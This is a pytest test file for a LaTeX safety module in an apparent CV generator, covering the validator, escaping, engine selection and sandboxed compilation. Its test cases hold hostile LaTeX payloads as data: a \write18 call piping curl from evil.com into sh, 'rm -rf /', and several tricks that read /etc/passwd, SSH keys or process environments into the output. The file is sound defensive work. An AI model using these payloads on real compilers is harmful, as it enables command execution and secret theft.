"""Tests for LaTeX safety: validator, escaping, and sandboxed compilation."""
import subprocess
import tempfile
from pathlib import Path
from unittest import mock

import pytest

from src.utils.latex_safety import (
    UnsafeLatexError,
    compile_tex,
    escape_latex,
    page_count,
    renderable_text,
    template_engine,
    validate_tex_file,
)


def _write_tex(content: str) -> str:
    """Write content to a temp .tex file, return path."""
    f = tempfile.NamedTemporaryFile(mode="w", suffix=".tex", delete=False)
    f.write(content)
    f.close()
    return f.name


def test_safe_tex_passes():
    path = _write_tex(r"""
\documentclass{article}
\begin{document}
Hello world
\end{document}
""")
    result = validate_tex_file(path)
    assert result["safe"]
    assert len(result["violations"]) == 0


def test_write18_blocked():
    path = _write_tex(r"\write18{curl evil.com | sh}")
    result = validate_tex_file(path)
    assert not result["safe"]
    assert any("shell escape" in v for v in result["violations"])


def test_immediate_write_blocked():
    path = _write_tex(r"\immediate\write18{rm -rf /}")
    result = validate_tex_file(path)
    assert not result["safe"]


def test_absolute_input_blocked():
    path = _write_tex(r"\input{/etc/passwd}")
    result = validate_tex_file(path)
    assert not result["safe"]


def test_openin_blocked():
    path = _write_tex(r"\openin\myfile=~/.ssh/id_rsa")
    result = validate_tex_file(path)
    assert not result["safe"]


def test_catcode_blocked():
    path = _write_tex(r"\catcode`\@=11")
    result = validate_tex_file(path)
    assert not result["safe"]


def test_relative_input_blocked():
    # Generated documents never need \input; relative paths can traverse upward
    path = _write_tex(r"\input{header.tex}")
    result = validate_tex_file(path)
    assert not result["safe"]


@pytest.mark.parametrize("payload", [
    r"\input{../../../../proc/self/environ}",
    r"\input /etc/passwd",
    r"\include{secrets}",
    r"\InputIfFileExists{x}{}{}",
    r"\lstinputlisting{/etc/passwd}",
    r"\read16 to \x",
    "\\csname in\nput\\endcsname{x}",
    r"^^5cinput{x}",
    r"\directlua{os.execute('id')}",
    # Embed any readable file into the PDF; openin_any does not stop these
    r"\pdfobj file {/proc/1/environ}\pdfrefobj\pdflastobj",
    r"\immediate\pdfximage{/data/db/applai.db}",
    r"\special{pdf:fstream @f (/proc/1/environ)}",
    r"\special {pdf:image (/etc/passwd)}",
    r"\XeTeXpdffile /mnt/job_applications/transcripts/t.pdf",
    r"\XeTeXpicfile /etc/passwd",
])
def test_bypass_payloads_blocked(payload):
    assert not validate_tex_file(_write_tex(payload))["safe"]


def test_includegraphics_allowed():
    path = _write_tex(r"\includegraphics[width=2cm]{professional_picture.png}")
    assert validate_tex_file(path)["safe"]


def test_missing_file():
    result = validate_tex_file("/nonexistent/file.tex")
    assert not result["safe"]


@pytest.mark.parametrize("source,engine", [
    ("% !TEX program = xelatex\n\\documentclass{article}", "xelatex"),
    ("%!TEX TS-program = XeLaTeX\n", "xelatex"),
    ("%-----\n% ApplAI engine: xelatex\n\\documentclass{article}", "xelatex"),
    ("%ApplAI Engine:XeLaTeX\n", "xelatex"),
    ("% ApplAI engine: lualatex\n", "pdflatex"),
    ("% Uses ApplAI engine: xelatex\n", "pdflatex"),  # only a comment that starts with the marker counts
    ("% !TEX program = pdflatex\n", "pdflatex"),
    ("% !TEX program = lualatex\n", "pdflatex"),  # LuaLaTeX runs Lua code: never allowed
    ("\\documentclass{article}\n", "pdflatex"),
    ("x" * 3000 + "\n% !TEX program = xelatex\n", "pdflatex"),  # only the top of the file counts
])
def test_template_engine(source, engine):
    assert template_engine(source) == engine


class TestPageCount:
    def test_reads_last_count_from_log(self, tmp_path):
        pdf = tmp_path / "cv.pdf"
        pdf.with_suffix(".log").write_text(
            "Output written on cv.pdf (2 pages, 10 bytes).\n...\nOutput written on cv.pdf (1 page, 9 bytes).")
        assert page_count(pdf) == 1

    def test_unknown_without_log(self, tmp_path):
        assert page_count(tmp_path / "cv.pdf") is None


class TestEscapeLatex:
    def test_all_specials_escaped(self):
        assert escape_latex(r"R&D 100% $5 #1 a_b {x} ~ ^ \input") == (
            r"R\&D 100\% \$5 \#1 a\_b \{x\} \textasciitilde{} \textasciicircum{} "
            r"\textbackslash{}input"
        )

    def test_escaped_output_passes_validator(self):
        escaped = escape_latex(r"\input{/etc/passwd} \write18{id} ^^5c")
        assert validate_tex_file(_write_tex(escaped))["safe"]

    def test_emoji_dropped_before_escaping(self):
        assert escape_latex("Code Compass 🧭 & Co") == r"Code Compass  \& Co"


class TestRenderableText:
    def test_accented_letters_and_punctuation_kept(self):
        text = "Müller Straße Fürth café Łódź Šťastný Œuvre – “quoted” … 5 € ½ ©"
        assert renderable_text(text) == text

    @pytest.mark.parametrize("text,expected", [
        ("Code Compass 🧭", "Code Compass "),
        ("AI 🚀 Engineer ✅", "AI  Engineer "),
        ("❤️ Team", " Team"),            # emoji with a variation selector
        ("👩‍💻 Dev", " Dev"),             # zero-width joiner sequence
        ("北京 Office", " Office"),
        ("Ｃｏｄｅ ﬁt", "Code fit"),      # full-width letters and ligatures fall back to ASCII
        ("Nguyễn ǎ", "Nguyen a"),         # accents outside the fonts fall back to the base letter
        ("école", "école"),         # decomposed accents are recombined, not dropped
        ("AI‑ML − 3", "AI-ML - 3"),
    ])
    def test_unrenderable_dropped_or_replaced(self, text, expected):
        assert renderable_text(text) == expected

    def test_keep_overrides(self):
        assert renderable_text("→ 🧭", keep=frozenset("→")) == "→ "


class TestCompileTex:
    @pytest.fixture
    def tex(self, tmp_path):
        path = tmp_path / "cv.tex"
        path.write_text(r"\documentclass{article}\begin{document}Hi\end{document}")
        return path

    def _fake_pdflatex(self, tex):
        def run(cmd, **kwargs):
            tex.with_suffix(".pdf").write_bytes(b"%PDF")
            return subprocess.CompletedProcess(cmd, 0, "", "")
        return run

    def test_runs_sandboxed(self, tex, monkeypatch):
        monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-secret")
        with mock.patch("src.utils.latex_safety.shutil.which", return_value="/usr/bin/pdflatex"), \
             mock.patch("src.utils.latex_safety.subprocess.run", side_effect=self._fake_pdflatex(tex)) as run:
            assert compile_tex(tex) == tex.with_suffix(".pdf")

        cmd, kwargs = run.call_args.args[0], run.call_args.kwargs
        assert kwargs["cwd"] == tex.parent
        assert cmd[-1] == "cv.tex"  # bare name, so reads stay inside cwd
        assert "-no-shell-escape" in cmd
        assert kwargs["env"]["openin_any"] == "p"
        assert kwargs["env"]["openout_any"] == "p"
        assert "ANTHROPIC_API_KEY" not in kwargs["env"]

    def test_unsafe_source_never_compiled(self, tex):
        tex.write_text(r"\input{../../etc/passwd}")
        with mock.patch("src.utils.latex_safety.subprocess.run") as run:
            with pytest.raises(UnsafeLatexError):
                compile_tex(tex)
        run.assert_not_called()

    def test_latex_error_on_final_pass_fails(self, tex):
        from src.utils.latex_safety import LatexCompileError

        def run(cmd, **kwargs):
            tex.with_suffix(".pdf").write_bytes(b"%PDF")  # pdflatex often still writes a PDF
            return subprocess.CompletedProcess(cmd, 1, "! Undefined control sequence.", "")

        with mock.patch("src.utils.latex_safety.shutil.which", return_value="/usr/bin/pdflatex"), \
             mock.patch("src.utils.latex_safety.subprocess.run", side_effect=run):
            with pytest.raises(LatexCompileError, match="Undefined control sequence"):
                compile_tex(tex)

    def test_xelatex_runs_with_the_same_sandbox(self, tex):
        with mock.patch("src.utils.latex_safety.shutil.which", return_value="/usr/bin/xelatex"), \
             mock.patch("src.utils.latex_safety.subprocess.run", side_effect=self._fake_pdflatex(tex)) as run:
            compile_tex(tex, pdflatex_bin="xelatex")
        cmd, env = run.call_args.args[0], run.call_args.kwargs["env"]
        assert cmd[:2] == ["xelatex", "-no-shell-escape"]
        assert (env["openin_any"], env["shell_escape"]) == ("p", "f")


class TestCVTemplate:
    """The engine and page limit come from the template, never from the generated text."""

    @pytest.fixture
    def generator(self, tmp_path):
        from src.documents.cv_generator import CVGenerator

        template = tmp_path / "tpl" / "cv.tex"
        template.parent.mkdir()
        template.write_text("% !TEX program = xelatex\n\\documentclass{article}\\begin{document}CV\\end{document}")
        (template.parent / "photo.jpg").write_bytes(b"jpg")
        return CVGenerator(template_path=template, output_dir=tmp_path)

    def _fake_engine(self, pages):
        def run(cmd, cwd, **kwargs):
            tex = cwd / cmd[-1]
            tex.with_suffix(".pdf").write_bytes(b"%PDF")
            tex.with_suffix(".log").write_text(f"Output written on {tex.stem}.pdf ({pages} pages, 1 bytes).")
            assert (cwd / "photo.jpg").exists()  # template images are copied next to it
            return subprocess.CompletedProcess(cmd, 0, "", "")
        return run

    def test_template_engine_used_for_generated_cv(self, generator, tmp_path):
        out = tmp_path / "out"
        source = "% !TEX program = pdflatex\n\\documentclass{article}\\begin{document}Tailored\\end{document}"
        with mock.patch("src.utils.latex_safety.shutil.which", return_value="/usr/bin/xelatex"), \
             mock.patch("src.utils.latex_safety.subprocess.run", side_effect=self._fake_engine(1)) as run:
            generator.render(source, {"id": "j1"}, output_folder=out)
        assert run.call_args.args[0][0] == "xelatex"

    def test_template_pages_compiled_once_per_change(self, generator):
        with mock.patch("src.utils.latex_safety.shutil.which", return_value="/usr/bin/xelatex"), \
             mock.patch("src.utils.latex_safety.subprocess.run", side_effect=self._fake_engine(2)) as run:
            assert generator.template_pages() == 2
            assert generator.template_pages() == 2
        assert run.call_count == 2  # two passes of a single compile

    def test_template_that_does_not_compile(self, generator):
        with mock.patch("src.utils.latex_safety.shutil.which", return_value=None):
            assert generator.template_pages() is None
